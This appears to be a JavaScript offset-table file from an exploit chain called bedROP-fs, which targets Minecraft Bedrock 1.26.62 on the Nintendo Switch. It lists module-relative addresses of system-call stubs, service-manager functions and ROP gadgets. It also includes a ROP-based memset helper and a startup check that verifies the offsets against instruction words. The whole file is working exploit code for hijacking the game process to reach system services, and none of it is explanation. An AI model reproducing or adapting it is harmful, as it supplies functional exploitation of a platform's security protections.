/*
 * bedROP-fs offset bindings — Minecraft Bedrock 1.26.62 (Switch 1 edition)
 *
 * Derived from the retail program NSO (ExeFS module "sdk") of the 1.26.62
 * update dump. sdk_base is the base of that module: the runner anchors it via
 * the GOT-loaded memcpy address (sdk_base = memcpy_addr - 0x583770), and
 * 0x583770 is the memcpy thunk (`b 0x6615d0`) in the sdk module.
 *
 * Every address below was verified against the module's disassembly.
 * Offsets are version specific — do not reuse on another game build.
 */

// ----- IPC / Service Manager -----
var IPC_SEND_DISPATCHER = sdk_base + 0x157df0n; // checks tpidrro_el0, svc #0x22 / #0x21
var SM_Initialize = sdk_base + 0x158fb0n; // InitializeHipcServiceResolution (connects "sm:")
var SM_GetService = sdk_base + 0x159120n; // GetServiceHandle(out*, name*, len)
var SM_Finalize = 0n; // not located; call sites skip a zero Finalize

// ----- Mount / filesystem -----
var F_FindMount = sdk_base + 0xae940n; // (out, name) wrapper -> MountTable::Find (this=sdk+0xb7d878); PLT tail at 0x648f40 -> 0xa7a00

// ----- Time / thread helpers -----
var F_Sleep = sdk_base + 0x1755b4n; // raw svc #0x0b (svcSleepThread) stub
var F_Tick = sdk_base + 0x140db0n; // mrs x0, cntpct_el0; ret
var F_CurrentThread = sdk_base + 0x140bc0n; // mrs x8, tpidrro_el0; ldr x0, [x8, #0x1F8]; ret

// ----- Handle management -----
var F_CloseHandle = sdk_base + 0x175644n; // svc #0x16

// ----- Address-based synchronization -----
// svc #0x34 WaitForAddress(address, arb_type, value, timeout_ns) and
// svc #0x35 SignalToAddress(address, signal_type, value, count). Not to be
// confused with the 0x1c/0x1d condvar calls (WaitProcessWideKeyAtomic/SignalProcessWideKey).
var F_WaitForAddress = sdk_base + 0x17588cn; // raw svc #0x34 stub
var F_SignalToAddress = sdk_base + 0x175774n; // raw svc #0x35 stub

// ----- Raw SVC thread wrappers (the wrapper captures out-values via x0) -----
var SVC_CreateThread = sdk_base + 0x17558cn; // svc #0x08; x0=&out_handle, ...
var SVC_StartThread = sdk_base + 0x1755a4n; // svc #0x09
var SVC_ExitThread = sdk_base + 0x1755acn; // svc #0x0a; never returns
var SVC_GetThreadPriority = sdk_base + 0x1755bcn; // svc #0x0c; x0=&out_prio, x1=handle
var SVC_GetThreadCoreMask = sdk_base + 0x1755dcn; // svc #0x0e; x0=&out_core, x1=&out_mask, x2=handle
var SVC_SetThreadCoreMask = sdk_base + 0x1755fcn; // svc #0x0f; w0=handle, w1=core, x2=mask
// svc #0x18 wrapper; the wrapper start (str x0,[sp,#-0x10]!) is required:
// 0x175658 is the bare svc instruction and skips the out-index store.
var SVC_WaitSync = sdk_base + 0x175654n;

// ----- Worker-thread ROP frame gadgets -----
// Frame layout matches threads.js: table+0x80 = call target (call4 loads [x8,#0x70]
// with x8 = table+0x10), sp+0x08 = call4, sp+0xd8 = saveResult64, sp+0x128 = next dispatch.
var GADGET_LOAD_TABLE = sdk_base + 0x50074n; // ldr x8,[x21]; add x0,x8,w20,uxtw; ...
var GADGET_CALL4 = sdk_base + 0x3b2070n; // mov x0..x3; ldr x8,[x8,#0x70]; blr x8; ...; ret
var GADGET_SAVE_RESULT = sdk_base + 0x1a8740n; // str x0,[x19]; ldr x19,[sp,#0x10]; ...; ret
var GADGET_LONGJMP = sdk_base + 0x5b2534n; // restores x19-x30, sp, d8-d15; br x30

// memcpy comes straight from the runner's own anchor.
var GADGET_MEMCPY = memcpy_addr;

// The SDK's memset was not located in the sdk module; gadgetMemset emulates it
// on top of GADGET_MEMCPY with a cached pattern buffer (see below).
var GADGET_MEMSET = 0n;

// Worker-frame byte store for SETB(dst, val): `strb w1, [x0]; ret`.
// (GADGET_MEMSET must not be used inside worker frames.)
var GADGET_SETB = sdk_base + 0x3dc0bcn;

// Calibrated at runtime by time.js; 31.25 MHz placeholder.
var SYSTEM_TICK_FREQUENCY_HZ = 31250000;

// ----- gadgetMemset: memset(dst, val, len) via memcpy -----

var _memfillBuf = 0n;
var _memfillVal = -1;

function gadgetMemset(dst, val, len) {
    dst = BigInt(dst);
    val = BigInt(val) & 0xFFn;
    len = BigInt(len);

    if (len <= 0n) {
        return;
    }

    if (len < 32n) {
        for (var i = 0n; i < len; i++) {
            write8(dst + i, val);
        }
        return;
    }

    if (_memfillBuf === 0n) {
        _memfillBuf = malloc(0x10000);
    }

    if (_memfillVal !== Number(val)) {
        var word = val;
        for (var s = 1; s < 8; s <<= 1) {
            word |= word << BigInt(8 * s);
        }
        for (var o = 0n; o < 0x10000n; o += 8n) {
            write64(_memfillBuf + o, word);
        }
        _memfillVal = Number(val);
    }

    var done = 0n;
    while (done < len) {
        var chunk = len - done < 0x10000n ? len - done : 0x10000n;
        call_rop(GADGET_MEMCPY, dst + done, _memfillBuf, chunk);
        done += chunk;
    }
}

// ----- startup integrity check -----
// The first instruction word at each entry point must match the 1.26.62 sdk
// module. A mismatch means the payload is running against a different build;
// abort before anything touches the system. The wrapper starts (str x0 /
// stp x0, x1) are part of the signature: calling the bare svc inside a wrapper
// skips its out-value store and is a silent mis-call.
(function verifyBedropOffsets() {
    if (typeof read32 !== "function" || typeof sdk_base === "undefined") {
        return;
    }

    var expect = [
        ["IPC_SEND_DISPATCHER", IPC_SEND_DISPATCHER, 0xa9bf7bfd],
        ["SM_Initialize", SM_Initialize, 0xa9bc7bfd],
        ["SM_GetService", SM_GetService, 0xa9be7bfd],
        ["F_FindMount", F_FindMount, 0xaa0103e2],
        ["F_CloseHandle", F_CloseHandle, 0xd40002c1],
        ["SVC_CreateThread", SVC_CreateThread, 0xf81f0fe0],
        ["SVC_StartThread", SVC_StartThread, 0xd4000121],
        ["SVC_ExitThread", SVC_ExitThread, 0xd4000141],
        ["SVC_GetThreadPriority", SVC_GetThreadPriority, 0xf81f0fe0],
        ["SVC_GetThreadCoreMask", SVC_GetThreadCoreMask, 0xa9bf07e0],
        ["SVC_SetThreadCoreMask", SVC_SetThreadCoreMask, 0xd40001e1],
        ["SVC_WaitSync", SVC_WaitSync, 0xf81f0fe0],
        ["F_WaitForAddress", F_WaitForAddress, 0xd4000681],
        ["F_SignalToAddress", F_SignalToAddress, 0xd40006a1],
        ["F_Sleep", F_Sleep, 0xd4000161],
        ["F_Tick", F_Tick, 0xd53be020],
        ["F_CurrentThread", F_CurrentThread, 0xd53bd068],
        ["GADGET_LOAD_TABLE", GADGET_LOAD_TABLE, 0xf94002a8],
        ["GADGET_CALL4", GADGET_CALL4, 0xaa1903e0],
        ["GADGET_SAVE_RESULT", GADGET_SAVE_RESULT, 0xf9000260],
        ["GADGET_LONGJMP", GADGET_LONGJMP, 0xa9405013],
        ["GADGET_SETB", GADGET_SETB, 0x39000001]
    ];

    var bad = [];

    for (var i = 0; i < expect.length; i++) {
        var got = Number(read32(expect[i][1]) & 0xffffffffn);

        if (got !== expect[i][2]) {
            bad.push(expect[i][0] + " (got 0x" + got.toString(16) + ")");
        }
    }

    if (bad.length) {
        throw new Error("offset table does not match the 1.26.62 sdk module: " + bad.join(", "));
    }
})();
